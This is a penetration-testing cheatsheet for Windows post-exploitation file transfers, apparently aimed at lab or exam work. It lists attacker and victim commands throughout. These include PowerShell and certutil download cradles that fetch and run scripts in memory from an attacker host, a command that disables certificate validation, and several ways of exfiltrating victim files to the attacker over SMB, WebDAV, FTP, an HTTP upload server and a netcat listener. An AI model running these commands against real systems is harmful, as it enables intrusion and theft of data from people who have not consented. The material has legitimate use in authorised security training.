# Windows File Transfers & Post-Initial Access Cheatsheet

## Quick Placeholder Guide
* **`<ATTACK_IP>`**: Your Kali VPN IP address (e.g., `10.10.14.x`).
* **`<PORT>`**: Port number (e.g., `80`, `8000`, `8080`, or `21`).
* **`<FILE_NAME>` / `<OUTPUT_FILE_NAME>`**: Exact file name (e.g., `winPEASx64.exe`, `upload.zip`).
* **`<SCRIPT_NAME>`**: PowerShell script name without `.ps1` (e.g., `PowerView`, `PSUpload`).
* **`<LOCAL_FOLDER_PATH>`**: Folder path on your Kali machine (e.g., `/home/kali/Pictures`).
* **`<WINDOWS_SAVE_PATH>`**: Folder on Victim Windows to save file (e.g., `C:\Users\Public`).
* **`<WINDOWS_TARGET_FILE_PATH>`**: Full path of file on Victim Windows to steal/upload (e.g., `C:\Users\Public\loot.zip`).
* **`<BASE64_STRING>`**: Long text string made from a file.

---

## Part 1: Post-Initial Access Checklist (Before File Transfer)

### 1. Fix Your Shell (Do Not Lose Access)
* **Victim (Linux — Get Full Interactive Shell):**
  ```bash
  python3 -c 'import pty; pty.spawn("/bin/bash")'
  ```

### 2. Check Who You Are, Privileges (`id` Equivalent), Hostname & Current Folder
*(Note: Windows does not have the `id` command; `whoami /all` shows user, SID, groups, and privileges).*

* **Victim (Windows — CMD `C:\...>`):**
  ```cmd
  whoami /all & hostname & cd
  ```
* **Victim (Windows — PowerShell `PS C:\...>`):**
  ```powershell
  whoami /all; hostname; pwd
  ```
* **Victim (Linux):**
  ```bash
  whoami && id && hostname && pwd
  ```

### 3. Check OS Version & Architecture (32-bit vs 64-bit)
* **Victim (Windows — CMD & PowerShell):**
  ```cmd
  systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
  ```
* **Victim (Linux):**
  ```bash
  uname -a && cat /etc/os-release
  ```

### 4. Go to a Writable Folder (Where You Can Save Files)
* **Victim (Windows — CMD & PowerShell):**
  ```cmd
  cd C:\Users\Public
  ```
* **Victim (Linux):**
  ```bash
  cd /tmp
  ```

### 5. Check Which Transfer Tools Exist on Victim
* **Victim (Windows — CMD `C:\...>`):**
  ```cmd
  where powershell certutil curl bitsadmin ftp 2>nul
  ```
* **Victim (Windows — PowerShell `PS C:\...>`):**
  *(Do not use `where` alone in PowerShell because PowerShell treats `where` as `Where-Object`)*:
  ```powershell
  where.exe powershell certutil curl bitsadmin ftp
  ```
  *Or using native PowerShell:*
  ```powershell
  Get-Command powershell, certutil, curl, bitsadmin, ftp -ErrorAction SilentlyContinue
  ```
* **Victim (Linux):**
  ```bash
  which wget curl python3 nc scp base64
  ```

### 6. Check If Victim Can Connect to Your Kali Machine
* **Attacker (Kali — Start Temporary Web Server on Port 80):**
  ```bash
  sudo python3 -m http.server 80
  ```
* **Victim (Windows PowerShell — Test Connection):**
  ```powershell
  iwr http://<ATTACK_IP> -UseBasicParsing
  ```
* **Victim (Linux — Test Connection):**
  ```bash
  curl -I http://<ATTACK_IP>
  ```

---

## Part 2: Download Methods (Attacker Kali $\rightarrow$ Victim Windows)

### A. SMB Transfer (Port 445 — No Password)
* **Attacker (Kali — Start Open SMB Share):**
  ```bash
  sudo impacket-smbserver share -smb2support <LOCAL_FOLDER_PATH>
  ```
* **Victim (Windows `cmd.exe` — Copy File):**
  ```cmd
  copy \\<ATTACK_IP>\share\<FILE_NAME> <WINDOWS_SAVE_PATH>\
  ```

### B. SMB Transfer with Username & Password (If Guest Access Is Blocked)
* **Attacker (Kali — Start SMB Share with Login):**
  ```bash
  sudo impacket-smbserver share -smb2support <LOCAL_FOLDER_PATH> -user test -password test
  ```
* **Victim (Windows `cmd.exe` — Connect Drive `n:` & Copy File):**
  ```cmd
  net use n: \\<ATTACK_IP>\share /user:test test
  copy n:\<FILE_NAME> <WINDOWS_SAVE_PATH>\
  ```

### C. PowerShell & CMD Web Downloads (HTTP / HTTPS)
* **Attacker (Kali — Start Web Server inside file's folder):**
  ```bash
  python3 -m http.server <PORT>
  ```
* **Victim (Windows PowerShell — Save File using `Net.WebClient`):**
  ```powershell
  (New-Object Net.WebClient).DownloadFile('http://<ATTACK_IP>:<PORT>/<FILE_NAME>', '<WINDOWS_SAVE_PATH>\<FILE_NAME>')
  ```
* **Victim (Windows PowerShell — Save File using `iwr`):**
  ```powershell
  iwr http://<ATTACK_IP>:<PORT>/<FILE_NAME> -UseBasicParsing -OutFile <WINDOWS_SAVE_PATH>\<FILE_NAME>
  ```
* **Victim (Windows `cmd.exe` — Download using `certutil` when PowerShell is blocked):**
  ```cmd
  certutil -urlcache -split -f "http://<ATTACK_IP>:<PORT>/<FILE_NAME>" <WINDOWS_SAVE_PATH>\<FILE_NAME>
  ```
* **Victim (Windows PowerShell — Run Script in RAM Without Saving):**
  ```powershell
  IEX (New-Object Net.WebClient).DownloadString('http://<ATTACK_IP>:<PORT>/<SCRIPT_NAME>.ps1')
  ```
* **Victim (Windows PowerShell — Ignore Fake SSL Certificate Error):**
  ```powershell
  [System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
  ```

### D. Base64 Copy-Paste (No Network Connection Needed)
* **Attacker (Kali — Get MD5 Hash & Convert File to Text):**
  ```bash
  md5sum <FILE_NAME>
  cat <FILE_NAME> | base64 -w 0; echo
  ```
* **Victim (Windows PowerShell — Turn Text Back into File & Check Hash):**
  ```powershell
  [IO.File]::WriteAllBytes("<WINDOWS_SAVE_PATH>\<FILE_NAME>", [Convert]::FromBase64String("<BASE64_STRING>"))
  Get-FileHash <WINDOWS_SAVE_PATH>\<FILE_NAME> -Algorithm md5
  ```

### E. FTP Download (Port 21)
* **Attacker (Kali — Start FTP Server):**
  ```bash
  sudo python3 -m pyftpdlib --port <PORT>
  ```
* **Victim (Windows PowerShell — Download via FTP):**
  ```powershell
  (New-Object Net.WebClient).DownloadFile('ftp://<ATTACK_IP>:<PORT>/<FILE_NAME>', '<WINDOWS_SAVE_PATH>\<FILE_NAME>')
  ```
* **Victim (Windows `cmd.exe` — Download via Basic Shell FTP Script):**
  ```cmd
  echo open <ATTACK_IP> <PORT> > ftpcommand.txt
  echo USER anonymous >> ftpcommand.txt
  echo binary >> ftpcommand.txt
  echo GET <FILE_NAME> >> ftpcommand.txt
  echo bye >> ftpcommand.txt
  ftp -v -n -s:ftpcommand.txt
  ```

---

## Part 3: Upload / Exfiltration Methods (Victim Windows $\rightarrow$ Attacker Kali)

### A. Base64 Copy-Paste (Steal File via Shell Text)
* **Victim (Windows PowerShell — Check Hash & Convert File to Text):**
  ```powershell
  Get-FileHash "<WINDOWS_TARGET_FILE_PATH>" -Algorithm md5
  [Convert]::ToBase64String((Get-Content -path "<WINDOWS_TARGET_FILE_PATH>" -Encoding byte))
  ```
* **Attacker (Kali — Turn Text Back into File & Check Hash):**
  ```bash
  echo -n '<BASE64_STRING>' | base64 -d > <OUTPUT_FILE_NAME>
  md5sum <OUTPUT_FILE_NAME>
  ```

### B. PowerShell Web Upload (`uploadserver` + `PSUpload.ps1`)
* **Attacker (Kali — Start Web Server to Share `PSUpload.ps1`):**
  ```bash
  python3 -m http.server 8000
  ```
* **Attacker (Kali — Start Upload Server to Receive Files):**
  ```bash
  python3 -m uploadserver <PORT>
  ```
* **Victim (Windows PowerShell — Load `PSUpload.ps1` in RAM & Upload File):**
  ```powershell
  IEX(New-Object Net.WebClient).DownloadString('http://<ATTACK_IP>:8000/PSUpload.ps1')
  Invoke-FileUpload -Uri http://<ATTACK_IP>:<PORT>/upload -File <WINDOWS_TARGET_FILE_PATH>
  ```

### C. PowerShell Send File to Netcat
* **Attacker (Kali — Start Netcat Listener):**
  ```bash
  nc -lvnp <PORT>
  ```
* **Victim (Windows PowerShell — Convert File to Text & Send to Netcat):**
  ```powershell
  $b64 = [System.convert]::ToBase64String((Get-Content -Path '<WINDOWS_TARGET_FILE_PATH>' -Encoding Byte))
  Invoke-WebRequest -Uri http://<ATTACK_IP>:<PORT>/ -Method POST -Body $b64
  ```
* **Attacker (Kali — Copy the Base64 body below the HTTP headers & decode):**
  ```bash
  echo -n '<RECEIVED_BASE64>' | base64 -d > <OUTPUT_FILE_NAME>
  ```

### D. WebDAV Upload (SMB Over Port 80 — Bypass Firewall)
* **Attacker (Kali — Start Open WebDAV Server):**
  ```bash
  sudo wsgidav --host=0.0.0.0 --port=80 --root=<LOCAL_FOLDER_PATH> --auth=anonymous
  ```
* **Victim (Windows `cmd.exe` — Copy File to Kali):**
  ```cmd
  copy <WINDOWS_TARGET_FILE_PATH> \\<ATTACK_IP>\DavWWWRoot\
  ```

### E. FTP Upload (Port 21)
* **Attacker (Kali — Start FTP Server with Write Permission):**
  ```bash
  sudo python3 -m pyftpdlib --port <PORT> --write
  ```
* **Victim (Windows PowerShell — Upload via FTP):**
  ```powershell
  (New-Object Net.WebClient).UploadFile('ftp://<ATTACK_IP>:<PORT>/<OUTPUT_FILE_NAME>', '<WINDOWS_TARGET_FILE_PATH>')
  ```
* **Victim (Windows `cmd.exe` — Upload via Basic Shell FTP Script):**
  ```cmd
  echo open <ATTACK_IP> <PORT> > ftpcommand.txt
  echo USER anonymous >> ftpcommand.txt
  echo binary >> ftpcommand.txt
  echo PUT <WINDOWS_TARGET_FILE_PATH> >> ftpcommand.txt
  echo bye >> ftpcommand.txt
  ftp -v -n -s:ftpcommand.txt
  ```
